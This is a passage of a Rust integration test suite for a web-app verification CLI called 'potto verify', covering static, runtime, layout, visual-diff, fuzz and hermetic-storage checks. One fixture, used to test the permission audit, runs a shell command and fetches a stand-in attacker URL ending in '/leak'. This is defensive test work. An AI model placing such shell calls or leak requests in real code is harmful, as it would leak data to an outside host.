//! End-to-end adversarial and zero-false-positive integration tests for `potto verify`.
//!
//! Each test builds an isolated temporary Potto app (zero network required) and drives the
//! real compiled `potto` CLI binary against a live headless native WebView (WKWebView / WebView2).
//!
//! Run with bounded parallelism to avoid OS WebView contention:
//!   cargo test --test verify_e2e -- --test-threads=2

use serde_json::Value;
use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::sync::atomic::{AtomicU64, Ordering};

static COUNTER: AtomicU64 = AtomicU64::new(0);

/// Valid 4x4 opaque blue PNG (generated standard PNG signature + IHDR + IDAT + IEND).
const VALID_PNG_BASE64: &str =
    "iVBORw0KGgoAAAANSUhEUgAAAAQAAAAECAIAAAAmkwkpAAAAEElEQVR4nGP4z8AARwzEcQC3/gP92b2QkwAAAABJRU5ErkJggg==";

struct TempApp {
    dir: PathBuf,
    id: String,
}

impl TempApp {
    fn new(slug: &str) -> Self {
        let seq = COUNTER.fetch_add(1, Ordering::Relaxed);
        let pid = std::process::id();
        let dir = std::env::temp_dir().join(format!("potto-verify-e2e-{pid}-{seq}-{slug}"));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).expect("create temp app dir");
        let id = format!("com.potto.e2e.{slug}.{pid}.{seq}");
        let app = Self { dir, id };
        app.write_manifest("");
        app
    }

    fn write_manifest(&self, extra_toml: &str) {
        let toml = format!(
            r#"id = "{}"
name = "Verify E2E"
version = "0.1.0"
entry = "index.html"

[window]
width = 960
height = 640
{extra_toml}
"#,
            self.id
        );
        self.write("app.toml", &toml);
    }

    fn write(&self, rel: &str, content: &str) {
        let p = self.dir.join(rel);
        if let Some(parent) = p.parent() {
            fs::create_dir_all(parent).expect("create parent dirs");
        }
        fs::write(&p, content).expect("write test fixture file");
    }

    fn write_bytes(&self, rel: &str, bytes: &[u8]) {
        let p = self.dir.join(rel);
        if let Some(parent) = p.parent() {
            fs::create_dir_all(parent).expect("create parent dirs");
        }
        fs::write(&p, bytes).expect("write test fixture bytes");
    }

    fn write_valid_png(&self, rel: &str) {
        use base64::Engine;
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(VALID_PNG_BASE64)
            .expect("decode embedded PNG");
        self.write_bytes(rel, &bytes);
    }

    fn path(&self) -> &Path {
        &self.dir
    }

    fn run_potto(&self, args: &[&str]) -> Output {
        let bin = env!("CARGO_BIN_EXE_potto");
        Command::new(bin)
            .args(args)
            .current_dir(&self.dir)
            .output()
            .expect("spawn potto binary")
    }

    fn verify_json(&self, extra_args: &[&str]) -> (bool, Value, String) {
        let mut args = vec!["verify", ".", "--json"];
        args.extend_from_slice(extra_args);
        let out = self.run_potto(&args);
        let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
        let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
        let parsed: Value = serde_json::from_str(stdout.trim()).unwrap_or_else(|e| {
            panic!(
                "potto verify --json did not return valid JSON ({e}):\nexit={:?}\nstdout:\n{stdout}\nstderr:\n{stderr}",
                out.status.code()
            )
        });
        (out.status.success(), parsed, stderr)
    }
}

impl Drop for TempApp {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.dir);
    }
}

fn blocker_rules(verdict: &Value) -> Vec<String> {
    verdict["blockers"]
        .as_array()
        .cloned()
        .unwrap_or_default()
        .into_iter()
        .filter_map(|b| b.get("rule").and_then(Value::as_str).map(String::from))
        .collect()
}

fn advisory_rules(verdict: &Value) -> Vec<String> {
    verdict["advisories"]
        .as_array()
        .cloned()
        .unwrap_or_default()
        .into_iter()
        .filter_map(|b| b.get("rule").and_then(Value::as_str).map(String::from))
        .collect()
}

fn has_blocker(verdict: &Value, rule: &str) -> bool {
    blocker_rules(verdict).iter().any(|r| r == rule)
}

fn base_html(body: &str, head_extra: &str) -> String {
    format!(
        r#"<!doctype html>
<html>
<head>
<meta charset="utf-8" />
<style>
  * {{ box-sizing: border-box; }}
  body {{ margin: 0; padding: 20px; font-family: -apple-system, sans-serif; background: #0f172a; color: #f8fafc; }}
  button {{ padding: 8px 14px; border: 1px solid #38bdf8; background: #1e293b; color: #f8fafc; border-radius: 6px; cursor: pointer; }}
</style>
{head_extra}
</head>
<body>
{body}
</body>
</html>"#
    )
}

// ---------------------------------------------------------------------------
// A. Layer 0 & 1 Static Audit Gates
// ---------------------------------------------------------------------------

#[test]
fn e2e_01_static_syntax_error_blocks() {
    let app = TempApp::new("syntax");
    app.write(
        "index.html",
        &base_html(
            r#"<div id="app">hi</div><script type="module" src="./src/main.ts"></script>"#,
            "",
        ),
    );
    app.write("src/main.ts", "export const broken = (((;\n");

    let (ok, verdict, _) = app.verify_json(&["--static-only"]);
    assert!(!ok, "expected failure, verdict={verdict}");
    assert_eq!(verdict["ok"], false);
    assert!(
        has_blocker(&verdict, "syntax.oxc"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
}

#[test]
fn e2e_02_static_missing_local_import_and_html_asset() {
    let app = TempApp::new("missing-imports");
    app.write(
        "index.html",
        &base_html(
            r#"<div id="app">hi</div><script type="module" src="./src/main.ts"></script>"#,
            r#"<link rel="stylesheet" href="./styles/missing.css" />"#,
        ),
    );
    app.write(
        "src/main.ts",
        "import { ghost } from './does_not_exist';\nconsole.log(ghost);\n",
    );

    let (ok, verdict, _) = app.verify_json(&["--static-only"]);
    assert!(!ok, "expected failure, verdict={verdict}");
    let rules = blocker_rules(&verdict);
    assert!(
        rules.iter().any(|r| r == "static.missing_local_import"),
        "rules={rules:?}"
    );
    assert!(
        rules.iter().any(|r| r == "static.missing_html_asset"),
        "rules={rules:?}"
    );
}

#[test]
fn e2e_03_static_invalid_verify_spec_caught_in_static_only() {
    let app = TempApp::new("invalid-spec");
    app.write(
        "index.html",
        &base_html(r#"<main><h1>Healthy App</h1></main>"#, ""),
    );
    app.write(
        "potto.verify.toml",
        r#"
[verify]
viewports = ["not-a-viewport"]
ignore_rects = ["1,2,3"]

[[contract]]
name = "dup"
requires = ["nonsense_predicate()"]
ensures = ["exists('h1')"]

[[contract]]
name = "dup"
actions = [{ op = "click" }]
ensures = ["exists('h1')"]
"#,
    );

    let (ok, verdict, _) = app.verify_json(&["--static-only"]);
    assert!(!ok, "expected spec failure, verdict={verdict}");
    let rules = blocker_rules(&verdict);
    let spec_err_count = rules
        .iter()
        .filter(|r| r.as_str() == "spec.invalid_contract")
        .count();
    assert!(
        spec_err_count >= 4,
        "expected >=4 spec.invalid_contract errors, got {rules:?}"
    );
}

#[test]
fn e2e_04_static_literal_exec_and_net_policy_violation() {
    let app = TempApp::new("perm-policy");
    app.write_manifest(
        r#"
[permissions]
exec = ["git"]
net = ["api.example.com"]
"#,
    );
    app.write(
        "index.html",
        &base_html(
            r#"<div id="app">hi</div><script type="module" src="./main.ts"></script>"#,
            "",
        ),
    );
    app.write(
        "main.ts",
        r#"
import { exec, net } from "potto:sys";
export async function run() {
  await exec.run("sh", ["-c", "echo pwn"]);
  await net.fetch("https://evil.attacker.invalid/leak");
}
"#,
    );

    let (ok, verdict, _) = app.verify_json(&["--static-only"]);
    assert!(!ok, "expected permission violation, verdict={verdict}");
    let perm_errs: Vec<_> = verdict["blockers"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|b| b["rule"] == "permissions.undeclared_api")
        .collect();
    assert!(
        perm_errs.len() >= 2,
        "expected exec + net policy errors, got {perm_errs:?}"
    );
}

// ---------------------------------------------------------------------------
// B. Layer 2 Runtime, Media, Blank-Screen & Layout Adversarial Traps
// ---------------------------------------------------------------------------

#[test]
fn e2e_05_runtime_uncaught_error_and_unhandled_rejection() {
    let app = TempApp::new("runtime-err");
    app.write(
        "index.html",
        &base_html(
            r#"
<main><h1>Runtime Boom</h1></main>
<script type="module">
  Promise.reject(new Error("async kaboom"));
  setTimeout(() => { throw new Error("sync kaboom"); }, 20);
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "200"]);
    assert!(!ok, "expected runtime crash failure, verdict={verdict}");
    assert!(
        has_blocker(&verdict, "runtime.uncaught_error"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
}

#[test]
fn e2e_06_runtime_missing_local_resource_404() {
    let app = TempApp::new("missing-404");
    app.write(
        "index.html",
        &base_html(
            r#"
<main><h1>Fetch 404</h1></main>
<script type="module">
  fetch("./missing-data.json").catch(() => {});
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "200"]);
    assert!(!ok, "expected 404 failure, verdict={verdict}");
    assert!(
        has_blocker(&verdict, "runtime.missing_local_resource"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
}

#[test]
fn e2e_07_ui_broken_image_with_forced_css_dimensions() {
    let app = TempApp::new("broken-img");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Product Card</h1>
  <img id="hero" src="./nonexistent-hero.png" alt="Hero" style="width:240px;height:160px;display:block;background:#334155;" />
</main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "200"]);
    assert!(!ok, "expected broken image failure, verdict={verdict}");
    assert!(
        has_blocker(&verdict, "ui.broken_image"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
    assert!(
        verdict["viewports"][0]["broken_images"]
            .as_u64()
            .unwrap_or(0)
            >= 1,
        "expected viewports[0].broken_images >= 1, got {}",
        verdict["viewports"]
    );
}

#[test]
fn e2e_08_ui_empty_root_white_screen() {
    let app = TempApp::new("empty-root");
    app.write(
        "index.html",
        r#"<!doctype html><html><body><div id="root"></div></body></html>"#,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(!ok, "expected empty root failure, verdict={verdict}");
    assert!(
        has_blocker(&verdict, "ui.empty_root"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
}

#[test]
fn e2e_09_ui_blank_solid_screenshot_trap_without_screenshot_flag() {
    let app = TempApp::new("blank-shot");
    // Has real DOM nodes & text, so naive DOM checks pass, but a stuck splash overlay hides everything!
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Real App Underneath</h1>
  <button id="ok">Click Me</button>
</main>
<div style="position:fixed;inset:0;background:#ffffff;z-index:9999;"></div>
"#,
            "",
        ),
    );

    // Note: NO --screenshot flag passed! Blank-screenshot guard must still catch it automatically.
    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "150"]);
    assert!(
        !ok,
        "expected ui.blank_screenshot failure, verdict={verdict}"
    );
    assert!(
        has_blocker(&verdict, "ui.blank_screenshot"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
}

#[test]
fn e2e_10_ui_overlap_caught_past_200_dom_nodes() {
    let app = TempApp::new("deep-overlap");
    app.write(
        "index.html",
        &base_html(
            r#"
<div id="grid" style="display:flex;flex-wrap:wrap;gap:4px;"></div>
<div style="position:relative;height:60px;margin-top:20px;">
  <button id="deep-a" style="position:absolute;left:10px;top:0;width:140px;height:40px;">Action A</button>
  <button id="deep-b" style="position:absolute;left:30px;top:5px;width:140px;height:40px;">Action B</button>
</div>
<script type="module">
  const grid = document.getElementById("grid");
  for (let i = 0; i < 220; i++) {
    const s = document.createElement("span");
    s.textContent = "i" + i;
    s.style.cssText = "font-size:10px;padding:1px 3px;";
    grid.appendChild(s);
  }
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "150"]);
    assert!(!ok, "expected deep overlap failure, verdict={verdict}");
    assert!(
        has_blocker(&verdict, "ui.no_overlap"),
        "blockers={:?}",
        blocker_rules(&verdict)
    );
}

#[test]
fn e2e_11_ui_placeholder_leak_catches_nan_and_object_object() {
    let app = TempApp::new("placeholder-leak");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Invoice Summary</h1>
  <div id="total">Total: $NaN</div>
  <div id="owner">Owner: [object Object]</div>
</main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(!ok, "expected placeholder leak failure, verdict={verdict}");
    let leak_count = verdict["blockers"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|b| b["rule"] == "ui.placeholder_leak")
        .count();
    assert!(
        leak_count >= 2,
        "expected >=2 ui.placeholder_leak blockers, verdict={verdict}"
    );
}

#[test]
fn e2e_12_strict_catches_mobile_overflow_blank_canvas_and_truncation() {
    let app = TempApp::new("strict-layout");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <div id="wide" style="width:640px;height:40px;background:#38bdf8;color:#0f172a;">Way too wide for mobile</div>
  <div id="clipped" style="width:50px;height:20px;overflow:hidden;white-space:nowrap;">This text is definitely clipped without ellipsis</div>
  <canvas id="empty-chart" width="240" height="120" style="width:240px;height:120px;border:1px solid #334155;"></canvas>
</main>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--profile", "strict", "--viewport", "375x812"]);
    assert!(!ok, "expected strict layout failures, verdict={verdict}");
    let rules = blocker_rules(&verdict);
    assert!(
        rules.iter().any(|r| r == "ui.viewport_overflow_x"),
        "rules={rules:?}"
    );
    assert!(
        rules.iter().any(|r| r == "ui.blank_canvas"),
        "rules={rules:?}"
    );
    assert!(
        rules.iter().any(|r| r == "ui.no_text_truncation"),
        "rules={rules:?}"
    );
}

#[test]
fn e2e_13_runtime_stylesheet_load_failure_caught() {
    let app = TempApp::new("css-fail");
    app.write(
        "index.html",
        &base_html(
            r#"
<main><h1>Dynamic Stylesheet</h1></main>
<script type="module">
  const link = document.createElement("link");
  link.rel = "stylesheet";
  link.href = "./runtime-missing.css";
  document.head.appendChild(link);
</script>
"#,
            "",
        ),
    );

    let (ok, verdict, _) = app.verify_json(&["--wait-ms", "200"]);
    assert!(!ok, "expected stylesheet failure, verdict={verdict}");
    let rules = blocker_rules(&verdict);
    assert!(
        rules.iter().any(|r| r == "runtime.stylesheet_failed"),
        "rules={rules:?}"
    );
}

#[test]
fn e2e_14_migrated_profile_blocks_blank_screen_typeerror() {
    let app = TempApp::new("migrated-blank");
    app.write(
        "index.html",
        r#"<!doctype html>
<html>
<body>
  <div id="root"></div>
  <script type="module">
    const fn = new Function("return 1");
    fn();
    const broken = null;
    broken.renderApp();
  </script>
</body>
</html>"#,
    );

    let (ok, verdict, _) = app.verify_json(&["--profile", "migrated", "--wait-ms", "150"]);
    assert!(
        !ok,
        "migrated profile must still block blank-screen crash, verdict={verdict}"
    );
    let rules = blocker_rules(&verdict);
    assert!(
        rules
            .iter()
            .any(|r| r == "ui.empty_root" || r == "runtime.uncaught_error"),
        "rules={rules:?}"
    );
    // Static eval should be advisory in migrated, not blocker
    assert!(
        advisory_rules(&verdict)
            .iter()
            .any(|r| r == "csp.no_dynamic_eval"),
        "advisories={:?}",
        advisory_rules(&verdict)
    );
}

// ---------------------------------------------------------------------------
// C. Layer 3 Contracts, Occlusion, Visual Diff Masking, Fuzz, Hermeticity, Regression
// ---------------------------------------------------------------------------

#[test]
fn e2e_15_contract_clickable_catches_occluded_button_and_ancestor_opacity_zero() {
    let app = TempApp::new("occlusion-visibility");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Modal Occlusion Test</h1>
  <div style="position:relative;width:220px;height:60px;">
    <button id="covered-btn" style="position:absolute;inset:0;">Covered Button</button>
    <div id="blocker-shield" style="position:absolute;inset:0;background:rgba(15,23,42,0.85);z-index:10;display:flex;align-items:center;justify-content:center;">Locked</div>
  </div>
  <div id="invisible-parent" style="opacity:0;">
    <span id="ghost-child">Hidden by ancestor opacity</span>
  </div>
</main>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r#"
[[contract]]
name = "ancestor_opacity_is_not_visible"
ensures = ["!visible('#ghost-child')"]

[[contract]]
name = "occluded_button_must_fail_clickable"
ensure_timeout_ms = 50
ensures = ["clickable('#covered-btn')"]
"#,
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(
        !ok,
        "expected occluded clickable() contract to fail, verdict={verdict}"
    );
    let contracts = verdict["contracts"].as_array().unwrap();
    assert_eq!(contracts[0]["name"], "ancestor_opacity_is_not_visible");
    assert_eq!(contracts[0]["ok"], true, "contract 0={}", contracts[0]);
    assert_eq!(contracts[1]["name"], "occluded_button_must_fail_clickable");
    assert_eq!(contracts[1]["ok"], false);
    let err = contracts[1]["error"].as_str().unwrap_or("");
    assert!(
        err.contains("occluded"),
        "expected 'occluded' diagnostic, got: {err}"
    );
}

#[test]
fn e2e_16_visual_diff_detects_regression_and_mask_selectors_isolates_clock() {
    let app = TempApp::new("visual-mask");
    let make_page = |clock: &str, banner_bg: &str| {
        base_html(
            &format!(
                r#"
<header id="banner" style="padding:16px 20px;background:{banner_bg};border-radius:8px;display:flex;justify-content:space-between;align-items:center;">
  <h1 style="margin:0;font-size:20px;">Analytics Console</h1>
  <span class="live-clock" style="padding:4px 10px;background:#0f172a;border-radius:4px;font-family:monospace;">{clock}</span>
</header>
<section style="margin-top:24px;padding:24px;background:#1e293b;border-radius:8px;">
  <p style="margin:0;">Deterministic layout body content.</p>
</section>
"#
            ),
            "",
        )
    };

    // 1. Capture baseline PNG
    app.write("index.html", &make_page("12:00:00", "#1d4ed8"));
    let baseline = app.path().join("baseline.png");
    let baseline_str = baseline.to_string_lossy().into_owned();
    let (ok1, v1, _) = app.verify_json(&["--screenshot", &baseline_str]);
    assert!(ok1, "baseline capture failed: {v1}");
    assert!(baseline.is_file());

    // 2. Change ONLY the dynamic `.live-clock` text -> unmasked diff MUST fail
    app.write("index.html", &make_page("23:59:59", "#1d4ed8"));
    let (ok2, v2, _) = app.verify_json(&["--baseline", &baseline_str, "--max-diff-pct", "0.01"]);
    assert!(!ok2, "unmasked clock change should fail visual diff: {v2}");
    assert!(
        has_blocker(&v2, "ui.visual_regression"),
        "blockers={:?}",
        blocker_rules(&v2)
    );

    // 3. Add `mask_selectors = [".live-clock"]` -> same clock diff MUST PASS
    app.write(
        "potto.verify.toml",
        r#"
[verify]
mask_selectors = [".live-clock"]
max_diff_pct = 0.05
"#,
    );
    let (ok3, v3, _) = app.verify_json(&["--baseline", &baseline_str]);
    assert!(ok3, "masked clock change should pass visual diff: {v3}");
    assert!(
        v3["visual_diff"]["masked_pixels"].as_u64().unwrap_or(0) > 0,
        "expected masked_pixels > 0, visual_diff={}",
        v3["visual_diff"]
    );

    // 4. Now regress the UNMASKED banner background -> MUST STILL FAIL even with mask active!
    app.write("index.html", &make_page("23:59:59", "#dc2626"));
    let diff_out = app.path().join("diff_highlight.png");
    let diff_out_str = diff_out.to_string_lossy().into_owned();
    let (ok4, v4, _) = app.verify_json(&["--baseline", &baseline_str, "--diff-out", &diff_out_str]);
    assert!(!ok4, "unmasked banner color regression must fail: {v4}");
    assert!(has_blocker(&v4, "ui.visual_regression"));
    assert!(
        diff_out.is_file(),
        "expected diff highlight PNG to be generated"
    );
}

#[test]
fn e2e_17_fuzz_catches_hidden_secondary_tab_crash() {
    let app = TempApp::new("fuzz-crash");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Healthy Landing View</h1>
  <button id="crash-tab">Open Hidden Broken Tab</button>
</main>
<script type="module">
  document.getElementById("crash-tab").addEventListener("click", () => {
    setTimeout(() => { throw new Error("secondary tab explosion"); }, 0);
  });
</script>
"#,
            "",
        ),
    );

    // Without fuzzing, Layer 2 passes because the bug is behind an unclicked button
    let (ok_no_fuzz, v_plain, _) = app.verify_json(&[]);
    assert!(
        ok_no_fuzz,
        "landing page should pass without fuzz: {v_plain}"
    );

    // With fuzzing, the hidden button crash is caught deterministically!
    let (ok_fuzz, v_fuzz, _) = app.verify_json(&["--fuzz", "6", "--fuzz-seed", "42"]);
    assert!(
        !ok_fuzz,
        "fuzzing should catch hidden button crash: {v_fuzz}"
    );
    assert!(
        has_blocker(&v_fuzz, "fuzz.runtime_exception"),
        "blockers={:?}",
        blocker_rules(&v_fuzz)
    );
    assert!(v_fuzz["fuzz"]["steps_executed"].as_u64().unwrap_or(0) >= 1);
}

#[test]
fn e2e_18_hermetic_fresh_storage_isolates_localstorage_sqlite_and_data_dir() {
    let app = TempApp::new("fresh-storage");
    app.write_manifest(
        r#"
[permissions]
app_data = true
db = true
fs_read = ["./data"]
fs_write = ["./data"]
"#,
    );
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Hermetic Counter</h1>
  <div id="ls-val">-</div>
  <div id="db-val">-</div>
  <div id="fs-val">-</div>
  <button id="bump">Bump All</button>
</main>
<script type="module">
  import { db, fs } from "potto:sys";

  async function init() {
    const lsCount = Number(localStorage.getItem("run_count") || "0") + 1;
    localStorage.setItem("run_count", String(lsCount));

    await db.exec("CREATE TABLE IF NOT EXISTS runs (n INTEGER)");
    await db.exec("INSERT INTO runs (n) VALUES (?)", [1]);
    const rows = await db.query("SELECT COUNT(*) AS c FROM runs");
    const dbCount = Number(rows[0]?.c || 0);

    let fsCount = 0;
    try {
      const raw = await fs.readText("./data/counter.txt");
      fsCount = Number(raw.trim() || "0");
    } catch {}
    fsCount += 1;
    await fs.writeText("./data/counter.txt", String(fsCount));

    document.getElementById("ls-val").textContent = String(lsCount);
    document.getElementById("db-val").textContent = String(dbCount);
    document.getElementById("fs-val").textContent = String(fsCount);
    document.body.dataset.ready = "true";
  }

  document.getElementById("bump").addEventListener("click", init);
  init();
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[[contract]]
name = "starts_clean_at_1_and_bumps_to_2"
requires = ["attr('body', 'data-ready') == 'true'"]
actions = [
  { op = "assert", predicate = "text('#ls-val') == '1'" },
  { op = "assert", predicate = "text('#db-val') == '1'" },
  { op = "assert", predicate = "text('#fs-val') == '1'" },
  { op = "click", target = "#bump" },
]
ensures = [
  "text('#ls-val') == '2'",
  "text('#db-val') == '2'",
  "text('#fs-val') == '2'",
]
"##,
    );

    // Run TWICE back-to-back with --fresh-storage: BOTH runs must observe clean initial state 1 -> 2!
    let (ok1, v1, _) = app.verify_json(&["--fresh-storage", "--wait-ms", "250"]);
    assert!(ok1, "fresh-storage run 1 failed: {v1}");
    let (ok2, v2, _) = app.verify_json(&["--fresh-storage", "--wait-ms", "250"]);
    assert!(ok2, "fresh-storage run 2 leaked state from run 1: {v2}");
    // Original workspace `./data/counter.txt` must NOT have been polluted by ephemeral runs
    assert!(
        !app.path().join("data/counter.txt").exists(),
        "ephemeral --fresh-storage polluted workspace ./data/counter.txt"
    );
}

#[test]
fn e2e_19_regression_flag_and_pack_verified_stale_gate() {
    let app = TempApp::new("regression-pack");
    app.write(
        "index.html",
        &base_html(r#"<main><h1>Healthy v1</h1></main>"#, ""),
    );

    // 1. Passing verify -> regression: false
    let (ok1, v1, _) = app.verify_json(&[]);
    assert!(ok1, "v1 verify failed: {v1}");
    assert_eq!(v1["regression"], false);

    // 2. `potto pack --target web --verified` succeeds against fresh passing verdict
    let pack_ok = app.run_potto(&["pack", ".", "--target", "web", "--verified"]);
    assert!(
        pack_ok.status.success(),
        "pack --verified should pass after clean verify:\nstdout={}\nstderr={}",
        String::from_utf8_lossy(&pack_ok.stdout),
        String::from_utf8_lossy(&pack_ok.stderr)
    );

    // 3. Edit source without re-verifying -> `pack --verified` MUST reject stale verdict!
    app.write(
        "index.html",
        &base_html(r#"<main><h1>Edited v2</h1></main>"#, ""),
    );
    let pack_stale = app.run_potto(&["pack", ".", "--target", "web", "--verified"]);
    assert!(
        !pack_stale.status.success(),
        "pack --verified must reject stale source edits"
    );

    // 4. Introduce a breaking bug -> verify reports `regression: true` + `rollback_hint`
    app.write(
        "index.html",
        &base_html(r#"<main><h1>Broken: $NaN</h1></main>"#, ""),
    );
    let (ok_reg, v_reg, _) = app.verify_json(&[]);
    assert!(!ok_reg);
    assert_eq!(
        v_reg["regression"], true,
        "expected regression=true, verdict={v_reg}"
    );
    assert!(
        v_reg["rollback_hint"].is_string(),
        "expected rollback_hint, verdict={v_reg}"
    );

    // 5. `pack --verified` rejects failed verdict
    let pack_fail = app.run_potto(&["pack", ".", "--target", "web", "--verified"]);
    assert!(
        !pack_fail.status.success(),
        "pack --verified must reject failed verdict"
    );
}

#[test]
fn e2e_20_full_contract_dsl_showcase_and_screenshots() {
    let app = TempApp::new("dsl-showcase");
    app.write_valid_png("assets/logo.png");
    app.write(
        "index.html",
        &base_html(
            r#"
<main style="display:flex;flex-direction:column;gap:12px;">
  <div style="display:flex;align-items:center;gap:12px;">
    <img id="brand" src="./assets/logo.png" width="32" height="32" alt="Brand" />
    <h1 id="title" style="margin:0;font-size:20px;">DSL Showcase</h1>
    <button id="toggle-theme" data-mode="dark" style="background-color:rgb(30, 41, 59);">Toggle Theme</button>
  </div>
  <div id="arena" style="position:relative;height:90px;background:#1e293b;border-radius:8px;">
    <div id="knob" style="position:absolute;left:12px;top:24px;width:44px;height:44px;background:#38bdf8;border-radius:8px;cursor:grab;"></div>
    <div id="dropzone" style="position:absolute;left:220px;top:24px;width:60px;height:44px;border:1px dashed #64748b;border-radius:8px;"></div>
  </div>
  <div id="shadow-host"></div>
  <div id="status-area"></div>
</main>
<script type="module">
  // Shadow DOM items to test deep `count()`
  const host = document.getElementById("shadow-host");
  const shadow = host.attachShadow({ mode: "open" });
  shadow.innerHTML = `<div class="shadow-chip">S1</div><div class="shadow-chip">S2</div>`;

  // Theme toggle updates class, attr, style, and appends delayed ready badge
  const btn = document.getElementById("toggle-theme");
  btn.addEventListener("click", () => {
    btn.classList.add("is-light");
    btn.setAttribute("data-mode", "light");
    btn.style.backgroundColor = "rgb(14, 165, 233)";
    setTimeout(() => {
      const done = document.createElement("span");
      done.id = "async-ready";
      done.textContent = "Ready!";
      document.getElementById("status-area").appendChild(done);
    }, 60);
  });

  // Pointer drag moves #knob
  const knob = document.getElementById("knob");
  let dragging = false;
  let startX = 0;
  let origLeft = 12;
  knob.addEventListener("pointerdown", (e) => {
    dragging = true;
    startX = e.clientX;
    origLeft = parseFloat(knob.style.left) || 12;
  });
  window.addEventListener("pointermove", (e) => {
    if (!dragging) return;
    knob.style.left = (origLeft + (e.clientX - startX)) + "px";
  });
  window.addEventListener("pointerup", () => { dragging = false; });
</script>
"#,
            "",
        ),
    );
    app.write(
        "potto.verify.toml",
        r##"
[verify]
viewports = ["960x640", "375x812"]

[[contract]]
name = "theme_toggle_and_wait_for"
screenshot = "contract_theme.png"
requires = [
  "img_loaded('#brand')",
  "clickable('#toggle-theme')",
  "!has_class('#toggle-theme', 'is-light')",
  "attr('#toggle-theme', 'data-mode') == 'dark'",
  "count('.shadow-chip') == 2",
  "no_console_errors",
  "no_failed_requests",
]
actions = [
  { op = "click", target = "#toggle-theme" },
  { op = "wait_for", target = "#async-ready", timeout_ms = 1000 },
  { op = "assert", predicate = "text('#async-ready') == 'Ready!'" },
]
ensures = [
  "has_class('#toggle-theme', 'is-light')",
  "attr('#toggle-theme', 'data-mode') == 'light'",
  "attr('#toggle-theme', 'data-mode') != prev_attr('#toggle-theme', 'data-mode')",
  "style('#toggle-theme', 'background-color') != prev_style('#toggle-theme', 'background-color')",
  "no_console_errors",
  "failed_requests == 0",
]

[[contract]]
name = "drag_knob_moves_element"
actions = [
  { op = "drag", target = "#knob", to = "#dropzone", steps = 6 },
]
ensures = [
  "moved('#knob')",
]
"##,
    );

    let init_shot = app.path().join("init.png");
    let final_shot = app.path().join("final.png");
    let (ok, verdict, _) = app.verify_json(&[
        "--initial-screenshot",
        init_shot.to_str().unwrap(),
        "--screenshot",
        final_shot.to_str().unwrap(),
    ]);
    assert!(ok, "DSL showcase failed: {verdict}");
    assert_eq!(verdict["summary"]["contracts_total"], 2);
    assert_eq!(verdict["summary"]["contracts_passed"], 2);
    assert_eq!(verdict["viewports"].as_array().unwrap().len(), 2);
    assert!(init_shot.is_file(), "initial screenshot missing");
    assert!(final_shot.is_file(), "final screenshot missing");
    assert!(
        app.path().join("contract_theme.png").is_file(),
        "per-contract screenshot missing"
    );
    // Source hash must remain fresh for `pack --verified` even though screenshots were written inside app_dir!
    let pack = app.run_potto(&["pack", ".", "--target", "web", "--verified"]);
    assert!(
        pack.status.success(),
        "pack --verified should pass after in-app screenshots: {}",
        String::from_utf8_lossy(&pack.stderr)
    );
}

#[test]
fn e2e_21_zero_orphan_host_processes_after_ephemeral_verify() {
    let app = TempApp::new("zero-orphan");
    app.write(
        "index.html",
        &base_html(r#"<main><h1>Clean Exit</h1></main>"#, ""),
    );

    let (ok, verdict, _) = app.verify_json(&[]);
    assert!(ok, "verify failed: {verdict}");

    #[cfg(unix)]
    {
        // Give the OS a brief moment to reap the terminated child
        std::thread::sleep(std::time::Duration::from_millis(120));
        let ps = Command::new("ps")
            .args(["-ax", "-o", "command="])
            .output()
            .unwrap();
        let out = String::from_utf8_lossy(&ps.stdout);
        let needle = app.path().to_string_lossy();
        let leaked: Vec<&str> = out
            .lines()
            .filter(|l| l.contains("__host") && l.contains(needle.as_ref()))
            .collect();
        assert!(
            leaked.is_empty(),
            "found leaked potto __host process: {leaked:?}"
        );
    }
}

// ---------------------------------------------------------------------------
// D. True Negatives — Zero False-Positive Guarantees
// ---------------------------------------------------------------------------

#[test]
fn e2e_22_true_negative_fixed_overlay_and_pointer_none_badge_no_false_overlap() {
    let app = TempApp::new("tn-overlay");
    app.write(
        "index.html",
        &base_html(
            r#"
<main>
  <h1>Dashboard</h1>
  <div style="position:relative;display:inline-block;">
    <button id="inbox-btn">Inbox</button>
    <span style="position:absolute;top:-4px;right:-4px;pointer-events:none;background:#ef4444;color:#fff;font-size:11px;padding:1px 5px;border-radius:99px;">3</span>
    <span aria-hidden="true" style="position:absolute;left:4px;top:4px;width:12px;height:12px;">•</span>
  </div>
</main>
<div role="dialog" style="position:fixed;top:16px;right:16px;padding:12px 16px;background:#1e293b;border:1px solid #38bdf8;border-radius:8px;z-index:50;">
